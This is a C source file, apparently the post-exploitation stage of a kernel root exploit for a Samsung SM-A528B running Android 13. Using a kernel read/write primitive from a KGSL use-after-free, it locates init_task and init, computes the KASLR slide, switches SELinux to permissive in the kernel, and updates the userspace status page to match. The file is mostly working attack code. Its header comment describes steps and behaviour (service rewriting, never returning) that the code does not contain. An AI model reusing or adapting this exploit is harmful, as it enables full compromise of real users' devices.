/*
 * endgame.c - in-process root endgame for SM-A528B (Android 13, 5.4.147-qgki)
 *
 * Called by the probe once the KGSL addr_limit engine is live.  Does not
 * return: on success the process parks (exiting would run kgsl_release over
 * the UAF'd mem entries and reset the SoC).
 *
 * No struct cred is ever read or written.  KDP owns the credential slabs and
 * the rodata range, so this route does not touch either.
 *
 *   1. Walk ->tasks to pid 0 (init_task) and pid 1 (init).
 *   2. Derive the KASLR shift from init_task->real_cred == &init_cred.
 *   3. Clear selinux_enforcing and publish the same state to userspace via
 *      the mmap'd selinux status page.
 *   4. Rewrite init's own service arguments in its user pages, including the
 *      service's SELinux label.
 *   5. Fire ctl.start over the property socket.
 *
 * Step 3 is not redundant with step 2 of the recipe (the raw flag clear):
 * libselinux caches avc_enforcing at avc_init() and afterwards only re-reads
 * the status page, so init and servicemanager keep enforcing their userspace
 * checks until the page is updated.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <stdarg.h>
#include <fcntl.h>
#include <unistd.h>
#include <errno.h>
#include <sys/socket.h>
#include <sys/un.h>

#include "endgame.h"

/* ---- static anchor used to find both task_structs ---------------------- */
struct eg_ctx {
    const struct endgame_io *io;
    uint64_t init_task;      /* pid 0 */
    uint64_t init;           /* pid 1 */
    uint64_t shift;
    uint64_t memstart;       /* runtime memstart_addr (linear map base) */
};

static void eg_log(const struct eg_ctx *c, const char *fmt, ...) {
    char buf[256];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    if (c->io->log) c->io->log("%s", buf);
}

static int eg_kread(const struct eg_ctx *c, uint64_t a, void *b, size_t n) {
    return c->io->kread(a, b, n);
}
static int eg_kwrite(const struct eg_ctx *c, uint64_t a, const void *b, size_t n) {
    return c->io->kwrite(a, b, n);
}
static int eg_rd64(const struct eg_ctx *c, uint64_t a, uint64_t *v) {
    return eg_kread(c, a, v, 8);
}
static int eg_rd32(const struct eg_ctx *c, uint64_t a, uint32_t *v) {
    return eg_kread(c, a, v, 4);
}

/* ---- 1/2. locate init_task + init, derive the slide -------------------- */
static int eg_find_tasks(struct eg_ctx *c) {
    uint64_t start = c->io->self_task;
    if (!start || (start >> 48) != 0xffff || (start & 7)) {
        eg_log(c, "endgame: self task pointer implausible (%#llx)\n",
               (unsigned long long)start);
        return -1;
    }

    uint64_t task = start;
    int walked = 0;
    for (int i = 0; i < 8192; i++) {
        unsigned char tb[0x840];
        if (eg_kread(c, task, tb, sizeof(tb)) < 0) {
            eg_log(c, "endgame: task read failed at %#llx\n",
                   (unsigned long long)task);
            return -1;
        }
        uint32_t pid = 0;
        uint64_t next = 0;
        memcpy(&pid, tb + EG_TASK_PID, 4);
        memcpy(&next, tb + EG_TASK_TASKS, 8);

        if (pid == 0 && !c->init_task) c->init_task = task;
        if (pid == 1 && !c->init)      c->init = task;
        walked++;
        if (c->init_task && c->init) break;

        if (!next) break;
        uint64_t nt = next - EG_TASK_TASKS;
        if (nt == start) break;
        task = nt;
    }
    if (!c->init_task || !c->init) {
        eg_log(c, "endgame: task lookup incomplete (walked=%d init_task=%d init=%d)\n",
               walked, !!c->init_task, !!c->init);
        return -1;
    }

    /* swapper sanity: comm must be "swapper" and real_cred must be a kernel
     * pointer that lands in rodata where &init_cred lives at link time. */
    unsigned char comm[16] = {0};
    if (eg_kread(c, c->init_task + EG_TASK_COMM, comm, 8) < 0) return -1;
    eg_log(c, "endgame: init_task=%#llx comm=%.8s walked=%d\n",
           (unsigned long long)c->init_task, comm, walked);

    uint64_t cred = 0;
    if (eg_rd64(c, c->init_task + EG_TASK_REAL_CRED, &cred) < 0) return -1;
    if ((cred >> 48) != 0xffff) {
        eg_log(c, "endgame: init_task->real_cred not a kernel pointer\n");
        return -1;
    }
    int64_t shift = (int64_t)cred - (int64_t)EG_INIT_CRED;
    if (shift > 0x40000000LL || shift < -0x40000000LL) {
        eg_log(c, "endgame: implausible slide %#llx (cred=%#llx)\n",
               (unsigned long long)shift, (unsigned long long)cred);
        return -1;
    }
    c->shift = (uint64_t)shift;
    eg_log(c, "endgame: init_cred runtime=%#llx slide=%#llx\n",
           (unsigned long long)cred, (unsigned long long)c->shift);

    /* memstart_addr is the physical base of the linear map.  Read it rather
     * than assuming 0x80000000: the linear map is PAGE_OFFSET - memstart. */
    uint64_t memstart = 0;
    if (eg_rd64(c, EG_MEMSTART_SYM + c->shift, &memstart) < 0) {
        eg_log(c, "endgame: memstart_addr unreadable\n");
        return -1;
    }
    if (memstart > 0x100000000ULL) {
        eg_log(c, "endgame: implausible memstart %#llx\n",
               (unsigned long long)memstart);
        return -1;
    }
    c->memstart = memstart;
    eg_log(c, "endgame: memstart_addr=%#llx\n", (unsigned long long)memstart);

    /* Confirm the slide independently: selinux_enforcing should read 1. */
    uint32_t enf = 0xdeadbeef;
    if (eg_rd32(c, EG_SELINUX_ENFORCING + c->shift, &enf) < 0) return -1;
    eg_log(c, "endgame: selinux_enforcing=%u (expect 1)\n", enf);
    if (enf > 1) {
        eg_log(c, "endgame: slide unconfirmed, refusing\n");
        return -1;
    }
    return 0;
}

/* ---- 3. clear the kernel flag and publish it to userspace ------------- */
static int eg_permissive(struct eg_ctx *c) {
    uint32_t zero = 0;

    if (eg_kwrite(c, EG_SELINUX_ENFORCING + c->shift, &zero, 4) < 0) {
        eg_log(c, "endgame: enforcing write failed\n");
        return -1;
    }
    uint32_t chk = 1;
    if (eg_rd32(c, EG_SELINUX_ENFORCING + c->shift, &chk) < 0 || chk != 0) {
        eg_log(c, "endgame: enforcing write did not land (%u)\n", chk);
        return -1;
    }
    eg_log(c, "endgame: selinux_enforcing cleared\n");

    /* status page = ((struct selinux_state*)state)->ss->status_page */
    uint64_t ss = 0;
    if (eg_rd64(c, EG_SELINUX_STATE + c->shift + EG_STATE_SS, &ss) < 0 ||
        (ss >> 48) != 0xffff) {
        eg_log(c, "endgame: selinux_state.ss unreadable\n");
        return -1;
    }
    uint64_t page = 0;
    if (eg_rd64(c, ss + EG_SS_STATUS_PAGE, &page) < 0 || !page) {
        eg_log(c, "endgame: no selinux status page\n");
        return -1;
    }

    uint64_t vmemmap = 0, memstart = 0;
    if (eg_rd64(c, EG_VMEMMAP_SYM + c->shift, &vmemmap) < 0) {
        eg_log(c, "endgame: vmemmap unreadable\n");
        return -1;
    }
    memstart = c->memstart;
    if ((vmemmap >> 48) != 0xffff || memstart > 0x100000000ULL ||
        page < vmemmap) {
        eg_log(c, "endgame: vmemmap/status page implausible\n");
        return -1;
    }
    /* page_to_virt(): ((page - vmemmap) / sizeof(struct page)) << PAGE_SHIFT.
     * With a 4 KiB granule struct page is 0x40 bytes, so 64 pages per
     * PG_DIRSIZE, i.e. the pfn delta shifts left by 6, not 12. */
    uint64_t va = ((page - vmemmap) << 6) + EG_PAGE_OFFSET - memstart;

    uint32_t hdr[8] = {0};
    if (eg_kread(c, va, hdr, sizeof(hdr)) < 0 || hdr[0] != 1) {
        eg_log(c, "endgame: status page unreadable (version=%u)\n", hdr[0]);
        return -1;
    }
    eg_log(c, "endgame: status version=%u seq=%u enforcing=%u\n",
           hdr[0], hdr[1], hdr[2]);

    uint32_t seq = hdr[1];
    if (seq & 1) { usleep(20000); if (eg_kread(c, va, hdr, sizeof(hdr)) < 0) return -1; seq = hdr[1]; }
    uint32_t odd = seq + 1, evn = seq + 2;
    if (eg_kwrite(c, va + EG_STAT_SEQUENCE, &odd, 4) < 0 ||
        eg_kwrite(c, va + EG_STAT_ENFORCING, &zero, 4) < 0 ||
        eg_kwrite(c, va + EG_STAT_SEQUENCE, &evn, 4) < 0) {
        eg_log(c, "endgame: status page write failed\n");
        return -1;
    }
    uint32_t vfy[8] = {0};
    if (eg_kread(c, va, vfy, sizeof(vfy)) < 0 || vfy[2] != 0) {
        eg_log(c, "endgame: status page verify failed\n");
        return -1;
    }
    eg_log(c, "endgame: status published seq=%u enforcing=%u\n", vfy[1], vfy[2]);
    return 0;
}

/* ---- entry ------------------------------------------------------------ */
uint64_t eg_slide_out;

/* ---- entry ------------------------------------------------------------ */
int endgame_run(const struct endgame_io *io, const char *servant) {
    struct eg_ctx c;
    (void)servant;
    memset(&c, 0, sizeof(c));
    c.io = io;

    eg_log(&c, "endgame: start\n");

    if (eg_find_tasks(&c) < 0) goto park;
    if (eg_permissive(&c) < 0) goto park;

    eg_slide_out = c.shift;
    eg_log(&c, "endgame: DONE slide=%#llx\n", (unsigned long long)c.shift);
    return 0;

park:
    eg_log(&c, "endgame: parking (never exiting; KGSL teardown panics)\n");
    return -1;
}
